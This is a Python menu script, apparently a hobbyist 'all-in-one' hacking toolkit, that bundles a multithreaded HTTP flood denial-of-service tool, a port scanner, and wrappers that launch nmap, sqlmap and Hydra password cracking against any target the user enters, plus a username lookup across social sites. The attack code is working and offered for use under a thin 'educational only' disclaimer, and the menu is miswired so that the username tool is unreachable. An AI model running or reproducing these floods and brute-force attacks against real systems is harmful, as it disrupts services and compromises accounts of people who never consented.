#!/usr/bin/env python3
# -*- coding: utf-8 -*-

# ============================================================
# ⚠️ DISCLAIMER – EDUCATIONAL PURPOSE ONLY ⚠️
# ============================================================
# This tool is for learning purposes only.
# Use it ONLY on your own devices.
# The author is NOT responsible for any misuse.
# ============================================================

import os
import sys
import subprocess
import time

# =============================================
#       DISCLAIMER
# =============================================
def disclaimer():
    print("\n" + "=" * 60)
    print("⚠️  IMPORTANT – EDUCATIONAL PURPOSE ONLY")
    print("Use this tool ONLY on your own devices.")
    print("The author is NOT responsible for any misuse.")
    print("=" * 60)
    confirm = input("\nDo you agree? (yes/no): ").strip().lower()
    if confirm != "yes":
        print("❌ Aborted.")
        sys.exit()
    os.system('clear')

# =============================================
#       TOOL 1: DOS ATTACK (HTTP Flood)
# =============================================
def dos_attack():
    print("\n🛠️  DOS Attack Tool")
    target = input("📡 Enter target URL (e.g., http://localhost:8080): ").strip()
    if not target:
        target = "http://localhost:8080"
    try:
        threads = int(input("⚙️  Number of threads (50-20000): ").strip())
    except:
        threads = 50

    print(f"\n🎯 Target: {target}")
    print(f"🧵 Threads: {threads}")
    print("🔴 Press Ctrl+C to stop\n")

    import requests
    import threading

    def flood():
        while True:
            try:
                requests.get(target, timeout=1)
            except:
                pass

    for _ in range(threads):
        t = threading.Thread(target=flood)
        t.daemon = True
        t.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Stopped.")

# =============================================
#       TOOL 2: PORT SCANNER
# =============================================
def port_scanner():
    print("\n🔍 Port Scanner")
    target = input("📡 Enter target IP: ").strip()
    try:
        start_port = int(input("🔢 Start port: ").strip())
        end_port = int(input("🔢 End port: ").strip())
    except:
        print("❌ Invalid input.")
        return

    import socket
    print(f"\n🔍 Scanning {target} from {start_port} to {end_port}...\n")
    open_ports = []
    for port in range(start_port, end_port + 1):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"[+] Port {port} is OPEN")
            open_ports.append(port)
        sock.close()

    if not open_ports:
        print("❌ No open ports found.")

# =============================================
#       TOOL 3: Nmap SCANNER
# =============================================
def nmap_tool():
    print("\n🌐 Nmap Scanner")
    target = input("📡 Enter target (IP or Domain): ").strip()
    ports = input("🔢 Ports (e.g., 22,80,443 or 1-1000): ").strip() or "1-1000"
    options = input("⚙️  Options (e.g., -sV -O): ").strip() or "-sV"

    try:
        cmd = ["nmap", options, "-p", ports, target]
        print(f"\n[+] Running: {' '.join(cmd)}\n")
        result = subprocess.run(cmd, capture_output=True, text=True)
        print(result.stdout)
        if result.stderr:
            print(f"⚠️ {result.stderr}")
    except FileNotFoundError:
        print("❌ Nmap not installed. Run: pkg install nmap")
    except Exception as e:
        print(f"⚠️ Error: {e}")

# =============================================
#       TOOL 4: IP LOGGER 
# =============================================
def ip_logger():
    print("\n📡 IP Logger (Simulation)")
    target = input("📡 Enter URL to test: ").strip()
    if not target:
        target = "https://example.com"

    import requests
    try:
        response = requests.get(target, timeout=5)
        ip = response.raw._connection.sock.getpeername()[0]
        print(f"[+] Detected IP: {ip}")
        print(f"[+] Approximate location: (simulated) Unknown")
    except Exception as e:
        print(f"❌ Connection failed: {e}")

# =============================================
#       TOOL 5: SQLMAP
# =============================================
def sqlmap_tool():
    print("\n🗄️  SQLmap Tool")
    url = input("📡 Enter target URL: ").strip()
    if not url:
        print("❌ URL required.")
        return

    try:
        cmd = ["sqlmap", "-u", url, "--batch", "--level=1"]
        print(f"\n[+] Running: {' '.join(cmd)}\n")
        result = subprocess.run(cmd, capture_output=True, text=True)
        print(result.stdout)
        if result.stderr:
            print(f"⚠️ {result.stderr}")
    except FileNotFoundError:
        print("❌ SQLmap not installed. Run: pkg install sqlmap")
    except Exception as e:
        print(f"⚠️ Error: {e}")

# =============================================
#       TOOL 6: HYDRA (Password Cracker)
# =============================================
def hydra_tool():
    print("\n🔐 Hydra Tool")
    service = input("🔐 Service (ssh/ftp/http): ").strip()
    target = input("📡 Target IP: ").strip()
    user = input("👤 Username: ").strip()
    wordlist = input("📂 Wordlist path: ").strip()

    if not all([service, target, user, wordlist]):
        print("❌ All fields are required.")
        return

    try:
        cmd = ["hydra", "-l", user, "-P", wordlist, target, service]
        print(f"\n[+] Running: {' '.join(cmd)}\n")
        result = subprocess.run(cmd, capture_output=True, text=True)
        print(result.stdout)
        if result.stderr:
            print(f"⚠️ {result.stderr}")
    except FileNotFoundError:
        print("❌ Hydra not installed. Run: pkg install hydra")
    except Exception as e:
        print(f"⚠️ Error: {e}")
#=====================================================
#                   user finder  
#                      O S I N T 
#=====================================================
# =============================================
#       TOOL 7: USER FINDER (OSINT)
# =============================================
def user_finder():
    print("\n🔍 User Finder – OSINT Tool")
    username = input("👤 Enter username to search: ").strip()
    if not username:
        print("❌ Username required.")
        return

    print(f"\n[+] Searching for '{username}' across platforms...\n")
    
    # platforms 
    platforms = {
        "Instagram": f"https://www.instagram.com/{username}",
        "Facebook": f"https://www.facebook.com/{username}",
        "Twitter": f"https://twitter.com/{username}",
        "YouTube": f"https://www.youtube.com/@{username}",
        "TikTok": f"https://www.tiktok.com/@{username}",
        "Snapchat": f"https://www.snapchat.com/add/{username}",
        "Reddit": f"https://www.reddit.com/user/{username}",
        "GitHub": f"https://github.com/{username}",
        "Pinterest": f"https://www.pinterest.com/{username}",
        "Tumblr": f"https://{username}.tumblr.com",
        "SoundCloud": f"https://soundcloud.com/{username}",
        "Spotify": f"https://open.spotify.com/user/{username}",
        "Twitch": f"https://www.twitch.tv/{username}",
        "Discord": f"https://discord.com/users/{username}",
        "Telegram": f"https://t.me/{username}",
        "WhatsApp": f"https://wa.me/{username}",
        "LinkedIn": f"https://www.linkedin.com/in/{username}",
        "VK": f"https://vk.com/{username}",
        "Imgur": f"https://imgur.com/user/{username}",
        "Flickr": f"https://www.flickr.com/people/{username}",
        "DeviantArt": f"https://www.deviantart.com/{username}",
        "Roblox": f"https://www.roblox.com/user.aspx?username={username}",
        "Steam": f"https://steamcommunity.com/id/{username}",
        "PlayStation": f"https://my.playstation.com/profile/{username}",
        "Xbox": f"https://gamertag.xbox.com/{username}",
        "Nintendo": f"https://www.nintendo.com/users/{username}",
        "Ebay": f"https://www.ebay.com/usr/{username}",
        "Amazon": f"https://www.amazon.com/gp/profile/{username}",
        "Google": f"https://plus.google.com/{username}",
        "WordPress": f"https://{username}.wordpress.com",
        "Medium": f"https://medium.com/@{username}",
        "Quora": f"https://www.quora.com/profile/{username}",
    }

    import requests
    found = []
    
    for platform, url in platforms.items():
        try:
            response = requests.get(url, timeout=3, allow_redirects=False)
            if response.status_code == 200:
                found.append(f"✅ {platform}: {url}")
                print(f"✅ {platform}: {url}")
            elif response.status_code == 301 or response.status_code == 302:
                # redirect
                found.append(f"🔀 {platform}: {url} (redirect)")
                print(f"🔀 {platform}: {url} (redirect)")
            else:
                print(f"❌ {platform}: Not found")
        except requests.exceptions.Timeout:
            print(f"⏰ {platform}: Timeout")
        except requests.exceptions.ConnectionError:
            print(f"⚠️ {platform}: Connection error")
        except:
            print(f"⚠️ {platform}: Error")
    
    # waht found
    print("\n" + "=" * 50)
    if found:
        print(f"[+] Found {len(found)} platforms:")
        for f in found:
            print(f"  {f}")
    else:
        print("❌ No platforms found for this username.")
    print("=" * 50)
    
    #save the results 
    save = input("\n💾 Save results to file? (yes/no): ").strip().lower()
    if save == "yes":
        with open(f"{username}_results.txt", "w") as f:
            f.write(f"User Finder Results for: {username}\n")
            f.write("=" * 50 + "\n")
            for platform, url in platforms.items():
                try:
                    response = requests.get(url, timeout=3)
                    if response.status_code == 200:
                        f.write(f"✅ {platform}: {url}\n")
                except:
                    pass
        print(f"✅ Results saved to {username}_results.txt")

# =============================================
#       MAIN MENU
# =============================================
def show_menu():
    print("\n" + "=" * 60)
    print("🛠️  All_in_one Tool – Educational Purpose Only")
    print("=" * 60)
    print("[1]  DOS Attack (HTTP Flood)")
    print("[2]  Port Scanner")
    print("[3]  Nmap Scanner")
    print("[4]  IP Logger (Simulation)")
    print("[5]  SQLmap")
    print("[6]  Hydra (Password Cracker)")
    print("[7]  UserFinder test")
    print("[8]  Update Tools (git pull)")
    print("[0]  Exit")
    print("=" * 60)

# =============================================
#       UPDATE TOOLS
# =============================================
def update_tools():
    print("\n📦 Updating tools...")
    subprocess.run(["git", "pull"])
    subprocess.run(["pip", "install", "-r", "requirements.txt", "--upgrade"])
    print("✅ Update complete.")

# =============================================
#       MAIN LOOP
# =============================================
def main():
    disclaimer()
    while True:
        show_menu()
        choice = input("⚙️  Enter your choice: ").strip()

        if choice == "0":
            print("thank u for use code if u have problem dev1 acc tiktok:crypto00082 dev2 insta:youssef______4180 👋 Goodbye.")
            break
        elif choice == "1":
            dos_attack()
        elif choice == "2":
            port_scanner()
        elif choice == "3": 
            nmap_tool()
        elif choice == "4":
            ip_logger()
        elif choice == "5":
            sqlmap_tool()
        elif choice == "6":
            hydra_tool()
        elif choice == "7":
            update_tools()
        else:
            print("❌ Invalid choice.")

        input("\nPress Enter to continue...")
        os.system('clear')

if __name__ == "__main__":
    main()
